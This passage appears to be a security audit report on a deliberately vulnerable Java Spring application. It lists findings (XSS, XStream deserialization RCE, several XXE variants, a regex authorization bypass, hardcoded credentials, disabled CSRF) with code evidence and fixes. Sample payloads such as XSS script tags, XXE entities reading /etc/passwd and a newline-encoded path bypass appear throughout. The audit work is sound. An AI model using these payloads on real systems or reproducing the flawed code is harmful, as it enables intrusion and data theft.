### [MEDIUM] Server-Side Forward with Attacker-Controlled Path Can Bypass Access Control
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:66-70`
- **CWE**: CWE-441
- **Evidence**:
```java
String url = request.getParameter("url");
RequestDispatcher rd = request.getRequestDispatcher(url);
try {
    rd.forward(request, response);
```
- **Explanation**: The `url` parameter is passed unsanitized to `request.getRequestDispatcher()` and forwarded server-side. Unlike a client redirect, a forward is dispatched internally; depending on the servlet/security filter configuration (filters commonly apply only to REQUEST dispatches, not FORWARD dispatches), an attacker can use this endpoint to reach resources they are not authorized to access directly, e.g. `/urlRedirect/forward?url=/admin` or with path traversal such as `?url=/../admin/panel`, bypassing authentication/authorization rules enforced on direct requests.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unsanitized request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `xss` request parameter is returned directly in the HTTP response body with no output encoding. An attacker can craft a URL such as `/xss/reflect?xss=<script>alert(document.cookie)</script>` and send it to a victim. Because the response is rendered by the browser as `text/html`, the injected JavaScript executes in the context of the application origin, enabling session/cookie theft, credential harvesting, or arbitrary actions on behalf of the victim.

### [HIGH] Stored XSS via attacker-controlled cookie value
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-46`
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/stored/store")
    @ResponseBody
    public String store(String xss, HttpServletResponse response) {
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
        return "Set param into cookie";
    }
```
- **Explanation**: The `xss` request parameter is stored verbatim into a browser cookie without any validation or encoding. The value is later reflected back unencoded by the `/xss/stored/show` endpoint, completing a stored (cookie-persisted) XSS. An attacker injects a payload like `<script>alert(1)</script>` via `/xss/stored/store?xss=<script>...</script>`, and the payload persists in the victim's cookie, executing every time the victim visits `/xss/stored/show`. Additionally, the cookie is set without the `HttpOnly` or `Secure` flags, making it readable by injected scripts.

### [HIGH] Stored XSS payload reflected from cookie without encoding
- **File**: `src/main/java/org/joychou/controller/XSS.java:57-58`
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/stored/show")
    @ResponseBody
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```
- **Explanation**: The value of the `xss` cookie is returned directly in the response body without HTML encoding. Any attacker-controlled cookie content (set via the `/stored/store` endpoint, or directly via a subdomain cookie-injection attack or an XSS on the same origin) is rendered as HTML/JavaScript in the victim's browser. This is the sink that completes the stored XSS chain: the injected script executes in the trusted application origin, allowing cookie theft and session hijacking.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unsafe XStream deserialization allowing Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28-29`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint deserializes attacker-controlled XML from the request body with `AnyTypePermission.ANY`, which disables XStream's type whitelist and allows the XML to instantiate arbitrary Java classes. An attacker can POST a crafted XML payload (e.g., a gadget chain such as `EventHandler`/`ProcessBuilder` or dynamic-proxy based chains, depending on the classpath) to `/xstream` with `Content-Type: application/xml`, resulting in remote code execution on the server. Even on patched XStream versions (≥ 1.4.11), explicitly granting `AnyTypePermission` re-enables the vulnerable behavior, as noted in the code comment itself. Impact is full server compromise.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XML External Entity (XXE) injection in XMLReader endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The raw request body is parsed by a default `XMLReader` with no hardening (no `disallow-doctype-decl`, external entities enabled by default). An attacker POSTs a DTD with an external entity (e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to `/xxe/xmlReader/vuln` to read local files, or uses `http://` URLs for SSRF/internal network probing. The parser result is discarded, so this is blind XXE; file exfiltration can still be achieved via out-of-band (parameter entity) techniques.

### [HIGH] XML External Entity (XXE) injection in SAXBuilder (JDOM2) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `SAXBuilder` with default configuration resolves external entities. A request to `/xxe/SAXBuilder/vuln` containing a DOCTYPE with an external entity allows arbitrary local file read and SSRF against internal services.

### [HIGH] XML External Entity (XXE) injection in SAXReader (dom4j) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j `SAXReader` with default settings resolves external entities. POSTing a malicious DTD to `/xxe/SAXReader/vuln` enables local file disclosure and SSRF.

### [HIGH] XML External Entity (XXE) injection in SAXParser endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The factory is not configured to disallow DTDs or external entities. `/xxe/SAXParser/vuln` accepts attacker XML that triggers external entity resolution (file read / SSRF).

### [HIGH] XML External Entity (XXE) injection in Digester endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Apache Commons Digester parses attacker-controlled XML with default (entity-resolving) configuration. `/xxe/Digester/vuln` allows XXE-based file disclosure and SSRF.

### [HIGH] XXE with response reflection in DocumentBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-255`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
...
buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
...
return buf.toString();
```
- **Explanation**: The parser has no XXE hardening, and — worse than the other endpoints — the parsed node text is reflected back in the HTTP response. An attacker POSTs to `/xxe/DocumentBuilder/vuln` an entity such as `<!ENTITY xxe SYSTEM "file:///etc/passwd">` inside a child node and receives the file contents directly in the response, making exploitation trivial and reliable (no blind/OOB exfiltration needed).

### [HIGH] XInclude-enabled XXE in DocumentBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
...
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude support is explicitly enabled without restricting external resources. A payload like `<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></root>` posted to `/xxe/DocumentBuilder/xinclude/vuln` causes local file contents to be parsed (and logged via the `response()` helper), enabling file disclosure and SSRF even without a DOCTYPE.

### [HIGH] XXE via unhardened XMLReader obtained from SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `XMLReader` from the default `SAXParser` resolves external entities. `/xxe/XMLReader/vuln` accepts a DOCTYPE with external entities, allowing local file read and SSRF.

### [HIGH] XXE in DocumentHelper (dom4j) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:391-392`
- **CWE**: CWE-611
- **Evidence**:
```
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` resolves external entities on dom4j versions prior to 2.1.1 (the code comment itself notes the fix requires upgrading dom4j ≥ 2.1.1). POSTing a malicious DTD to `/xxe/DocumentHelper/vuln` enables XXE-based file disclosure and SSRF on vulnerable dom4j versions.

### [HIGH] XXE via Spring Data JSON/XML projection (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-427`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
```
- **Explanation**: The `@ProjectedPayload` XMLBeam projection endpoint is vulnerable to CVE-2018-1259 when running a vulnerable Spring Data Commons/XMLBeam combination: XML input is parsed with external entity resolution enabled, and the extracted value (`user.getUserName()`) is reflected in the response. An attacker posts XML with an external entity as `//userName` to `/xxe/xmlbeam/vuln` and reads the file contents directly from the `hello, ...!` response.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) Injection in XLSX parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an attacker-supplied `.xlsx` file via multipart upload and parses it with `XSSFWorkbook` without disabling external entity resolution or DTD processing. An attacker crafts a malicious xlsx (e.g., injecting a DTD with an external entity into an internal XML part such as `[Content_Types].xml`, as noted in the class's own usage comment) and uploads it. When the OOXML parser processes the embedded XML, the external entity is resolved, allowing the attacker to read arbitrary files from the server (exfiltrated through the endpoint's response, since cell values are returned to the client), perform SSRF against internal services, or cause a denial of service (billion laughs / file parsing DoS on vulnerable POI versions). With POI ≤ 3.10 the XXE is directly exploitable; the fix is to upgrade to POI 3.15+ or explicitly disable DTDs/external entities in the underlying XML parser.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) Injection in xlsx-streamer XLSX parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The endpoint passes a user-supplied, unauthenticated multipart file directly to `xlsx-streamer`'s `StreamingReader.open()`. Versions of xlsx-streamer below 2.1.0 internally parse the XLSX (a ZIP of XML files, e.g. `xl/workbook.xml`) with an XML parser that does not disable external entities or DTDs. An attacker crafts a malicious `.xlsx` containing an XXE payload such as `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` inside `xl/workbook.xml` and uploads it. The parser resolves the external entity, allowing the attacker to read arbitrary files from the server, perform SSRF against internal services via `http://` entities, and in some configurations exfiltrate data through error messages or out-of-band channels. The fix, as noted in the code's own comments, is to upgrade xlsx-streamer to 2.1.0+ (or configure the underlying parser to disallow DTDs/external entities).

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Authorization bypass in regex path matcher (CVE-2022-22978 pattern)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-863
- **Evidence**:
```
.regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: `RegexRequestMatcher` applies the pattern with a full match against the decoded servlet path, and by default `.` does not match newline characters. An attacker can request a blocked path with a URL-encoded newline, e.g. `/black_path/x%0a` (decoded `/black_path/x\n`). The pattern `/black_path.*` fails to match because `.*` cannot cross the `\n`, so `denyAll()` is bypassed and the request falls through to `.anyRequest().authenticated()`, gaining access to a path that is supposed to be forbidden. This is exactly the flaw behind CVE-2022-22978 (which the code comment itself acknowledges). Fix by upgrading Spring Security or using `AntPathRequestMatcher`/`PathPatternRequestMatcher` instead of regex matchers.

### [HIGH] Hardcoded plaintext credentials
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113-114`
- **CWE**: CWE-798
- **Evidence**:
```
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Usernames and passwords are hardcoded in source code. Anyone with access to the repository, build artifacts, or decompiled classes obtains valid credentials — including the `ADMIN` role — and can authenticate to the application. Passwords are also stored in plaintext rather than hashed (e.g. `PasswordEncoder`/`{bcrypt}`), so any log or memory dump of the authentication manager leaks reusable secrets. Credentials must be externalized (env vars/vault) and stored as encoded hashes.

### [MEDIUM] CSRF protection can be disabled via configuration (disabled by default)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31-32,53`
- **CWE**: CWE-352
- **Evidence**:
```
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: CSRF enforcement is gated behind the `joychou.security.csrf.enabled` configuration flag, with the in-code fallback defaulting to `false`. When disabled (or misconfigured), the custom `csrfRequestMatcher` returns `false` for every request, so no CSRF token validation occurs at all while the application still uses cookie-based authentication (including `rememberMe`, line 86). An attacker can then mount classic cross-site request forgery attacks (e.g., against `/logout` or any state-changing endpoint) since `http.cors()` with the configured origins and `setAllowCredentials(true)` permits credentialed cross-origin requests. CSRF protection should not be a runtime-toggleable, default-off setting.

_No other vulnerabilities found._

## src/main/resources/logback-online.xml

### [LOW] JMX configurator exposes logback management without access control
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: The `<jmxConfigurator/>` element registers a Logback JMX MBean (`ch.qos.logback.jmx.Configurator`) in the platform MBean server. If the application runs with a JMX remote connector enabled (e.g., `-Dcom.sun.management.jmxremote.port=...` without authentication/SSL, which is a common misconfiguration in "online"/production environments as suggested by this file's name), any attacker who can reach the JMX port can invoke MBean methods to reload attacker-influenced logging configuration, change log levels to suppress audit/error logging (hiding attack traces), or trigger configuration reloads. Because exploitability depends on the JVM's JMX runtime configuration rather than this file alone, this is rated LOW rather than MEDIUM.
